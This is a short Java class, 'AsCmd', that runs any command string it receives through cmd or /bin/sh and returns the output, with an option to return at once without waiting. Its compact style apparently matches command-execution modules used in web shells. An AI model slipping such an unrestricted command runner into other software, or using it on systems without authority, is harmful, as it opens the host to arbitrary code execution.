import java.io.*;
import java.util.concurrent.*;
public class AsCmd implements Callable<String>{
String[] A;
public AsCmd(String[] A){this.A=A;}
public String call(){
String c=A[0];boolean w=A.length>1&&"1".equals(A[1]);boolean d=A.length>2&&"1".equals(A[2]);
try{
ProcessBuilder pb=w?new ProcessBuilder("cmd","/c",c):new ProcessBuilder("/bin/sh","-c",c);
pb.redirectErrorStream(true);
Process p=pb.start();
p.getOutputStream().close();
if(d)return "";
StringBuilder sb=new StringBuilder();
if(w){BufferedReader br=new BufferedReader(new InputStreamReader(p.getInputStream(),"GBK"));String l;while((l=br.readLine())!=null){sb.append(l).append('\n');}}
else{InputStream is=p.getInputStream();int a;while((a=is.read())!=-1)sb.append((char)a);}
return sb.toString();
}catch(Throwable t){return "ERR:"+t;}
}
}
